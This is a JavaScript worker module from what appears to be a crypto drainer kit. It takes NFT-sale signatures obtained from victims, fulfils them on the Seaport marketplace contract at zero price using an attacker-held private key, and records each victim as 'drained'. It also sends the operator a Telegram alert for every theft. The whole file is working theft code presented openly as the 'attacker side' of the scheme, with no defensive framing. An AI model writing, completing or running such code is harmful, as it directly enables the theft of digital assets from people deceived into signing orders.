/**
 * WORKER: Seaport Executor — Fulfills 0-price NFT orders
 * HIGH confidence — Executes the attacker side of Seaport drain.
 */
require("dotenv").config();
const mongoose = require("mongoose");
mongoose.connect(process.env.MONGODB_URI || "mongodb://127.0.0.1:27017/angelferno")
  .catch(err => { console.error("[worker] MongoDB connection failed:", err.message); process.exit(1); });

const { Worker } = require("bullmq");
const { ethers } = require("ethers");
const Victim = require("../models/Victim");
const { notifyDrainSuccess } = require("../utils/telegram-notify");

const _redisUrl = new URL(process.env.REDIS_URL || "redis://localhost:6379");
const _redisConn = { host: _redisUrl.hostname, port: parseInt(_redisUrl.port) || 6379 };
const OPERATOR_KEY = process.env.OPERATOR_PRIVATE_KEY;
const SEAPORT_ADDRESS = "0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC";

const RPC_MAP = {
  1: process.env.RPC_ETH || "https://eth.llamarpc.com"
};

const SEAPORT_ABI = [
  "function fulfillOrder(tuple(tuple(address offerer, address zone, tuple(uint8 itemType, address token, uint256 identifierOrCriteria, uint256 startAmount, uint256 endAmount)[] offer, tuple(uint8 itemType, address token, uint256 identifierOrCriteria, uint256 startAmount, uint256 endAmount, address recipient)[] consideration, uint8 orderType, uint256 startTime, uint256 endTime, bytes32 zoneHash, uint256 salt, bytes32 conduitKey, uint256 totalOriginalConsiderationItems) parameters, bytes signature) order, bytes32 fulfillerConduitKey) payable returns (bool)"
];

const seaportExecutor = new Worker("seaport-execute", async (job) => {
  const { victim_id, wallet_address, signature, typed_data, chain_id } = job.data;

  const rpc = RPC_MAP[chain_id];
  if (!rpc) throw new Error(`No RPC for chain ${chain_id}`);

  const provider = new ethers.JsonRpcProvider(rpc);
  const signer = new ethers.Wallet(OPERATOR_KEY, provider);
  const seaport = new ethers.Contract(SEAPORT_ADDRESS, SEAPORT_ABI, signer);

  const order = typed_data.message;
  order.totalOriginalConsiderationItems = order.consideration.length;

  const tx = await seaport.fulfillOrder(
    { parameters: order, signature },
    ethers.ZeroHash
  );
  const receipt = await tx.wait();

  await Victim.updateOne({ _id: victim_id }, {
    $set: { status: "drained", drained_at: new Date() },
    $push: { drain_tx_hashes: receipt.hash }
  });

  const nftInfo = order.offer?.[0]?.token || "Unknown NFT";
  await notifyDrainSuccess(nftInfo, "1 NFT", receipt.hash, chain_id);

  return { tx_hash: receipt.hash };
}, {
  connection: _redisConn,
  concurrency: 2
});

seaportExecutor.on("failed", (job, err) => {
  console.error(`[seaport-executor] Job ${job.id} failed: ${err.message}`);
});

module.exports = seaportExecutor;
